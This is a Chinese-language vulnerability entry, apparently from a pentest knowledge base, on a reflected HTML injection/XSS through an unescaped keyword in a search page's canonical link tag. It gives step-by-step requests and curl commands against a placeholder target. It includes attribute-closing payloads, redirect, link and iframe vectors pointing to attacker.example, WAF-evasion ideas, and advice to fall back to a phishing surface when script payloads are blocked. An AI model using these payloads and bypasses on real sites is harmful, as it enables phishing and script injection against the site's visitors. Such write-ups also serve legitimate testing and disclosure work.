# 搜索页 canonical href 未转义 → 反射型 HTML 注入/XSS

## 1. 前置条件

- 站点有搜索页 `/search.html?keyword=...`，且页面 `<head>` 里输出 canonical：
  `<link rel="canonical" href="https://<host>/search.html?keyword=<原始query>" />`
- 匿名可访问，无需 Cookie / 认证。
- 目标前置有 WAF（实测只拦带 `on*` 事件的 JS 载荷，不拦纯 HTML 标签）。
- 客户端需能直连目标 IP 并用 `--resolve` 指定 vhost（本机 fake-ip 代理会让请求落到代理页）。

## 2. 复现步骤与回显

### 步骤 1：确认反射点

```
GET /search.html?keyword=zzq7731 HTTP/1.1
Host: www.<目标域>
User-Agent: <正常浏览器 UA>
```

响应 `HTTP/1.1 200 OK`，约 38KB，正文含：

```html
<link rel="canonical" href="https://www.<目标域>/search.html?keyword=zzq7731" />
```

### 步骤 2：属性闭合（核心验证）

```
GET /search.html?keyword="><b>zzq HTTP/1.1
Host: www.<目标域>
User-Agent: <正常浏览器 UA>
```

响应 `200 OK`，正文含：

```html
<link rel="canonical" href="https://www.<目标域>/search.html?keyword="><b>zzq" />
```

`"` `<` `>` 全部按字面量落地，未做 HTML 实体化 → 已闭合 `href` 属性并注入 `<b>` 标签，**反射型 HTML 注入成立**（XSS 原语）。

### 步骤 3：WAF 边界

```
GET /search.html?keyword="><svg/onload=alert(1)> HTTP/1.1
Host: www.<目标域>
```

响应 `HTTP/1.1 302 → /`，0 字节（被前置层拦截）。说明 JS 执行面受 WAF 限制，但注入本身成立。

可继续尝试的无/弱事件向量：

- `"><a href=//attacker.example/>`
- `"><meta http-equiv=refresh content=0;url=//attacker.example/>`
- `"><iframe src=//attacker.example/>`
- 标签大小写混用、`<svg/onload%3d...>`、属性间换 `\t` / `\n`、`<img src=x onerror=...>`（多数仍会被拦）

## 3. 判据

| 情况 | 结论 |
|---|---|
| canonical 行里 `"` `<` `>` 逐字节原样出现 | 漏洞成立 |
| 出现 `&quot;` / `&lt;` / `&gt;` / `&#34;` | 已转义，不成立 |
| `%22` 等百分号编码原样回显、不解码 | 说明服务端不解码 query 的特殊字符，必须发送**字面量**字符（curl 加 `--path-as-is`） |
| 连 `"><b>x` 都 302/0B | 前置层全量拦截，注入不可达 |

## 4. 可执行命令（curl）

```bash
# 基线
curl -k -s --noproxy '*' --resolve "www.TARGETDOMAIN:443:TARGETIP" \
  -A "$ARTEX_UA" --path-as-is \
  'https://www.TARGETDOMAIN/search.html?keyword=zzq7731' | grep -o '<link rel="canonical"[^>]*>'

# 闭合验证
curl -k -s --noproxy '*' --resolve "www.TARGETDOMAIN:443:TARGETIP" \
  -A "$ARTEX_UA" --path-as-is \
  'https://www.TARGETDOMAIN/search.html?keyword="><b>zzq' | grep -o '<link rel="canonical"[^>]*>'

# WAF 边界
curl -k -s -i --noproxy '*' --resolve "www.TARGETDOMAIN:443:TARGETIP" \
  -A "$ARTEX_UA" --path-as-is \
  'https://www.TARGETDOMAIN/search.html?keyword="><svg/onload=alert(1)>' | head -20
```

浏览器验证时同样要把域名解析到真实 IP（hosts 或 `--host-resolver-rules`），不要走代理。

## 5. 失败排查

1. **回的是代理页/200 但正文完全不同** → 没加 `--noproxy '*'`。
2. **`%22` 原样回显** → 没加 `--path-as-is`，curl 自动编码了；该站 GET query 的编码字符不会被解码。
3. **回 404/默认站点页** → Host 错了或 IP 不是该 vhost 的真实后端（同 IP 多站群常见，用 `--resolve` 逐个试域名）。
4. **只有 302/0B** → WAF 拦，退回无事件属性的 HTML 注入向量，或改用 `<a>`/`<meta refresh>` 做钓鱼面。
5. **HEAD/短 UA 被拦** → 用完整 Chrome UA，必要时加 `Accept` / `Accept-Language`。

## 6. 影响面

反射型 HTML 注入可用于：伪造页面内容/诱导链（`<a>`、`<meta refresh>`、`<iframe>` 覆盖层）、配合 WAF 绕过达成 XSS、绕过某些 CSP 之外的 HTML 上下文限制。单条 medium，需与社工/短链结合才有实际收益。

## 7. 分类说明

本条目本质是反射型 XSS（vuln_class=xss）。知识库分类枚举里没有 xss，沿用库内既有惯例（同类反射型 XSS 条目归入 auth-bypass），检索时请直接搜 canonical / search.html / 反射型 HTML 注入。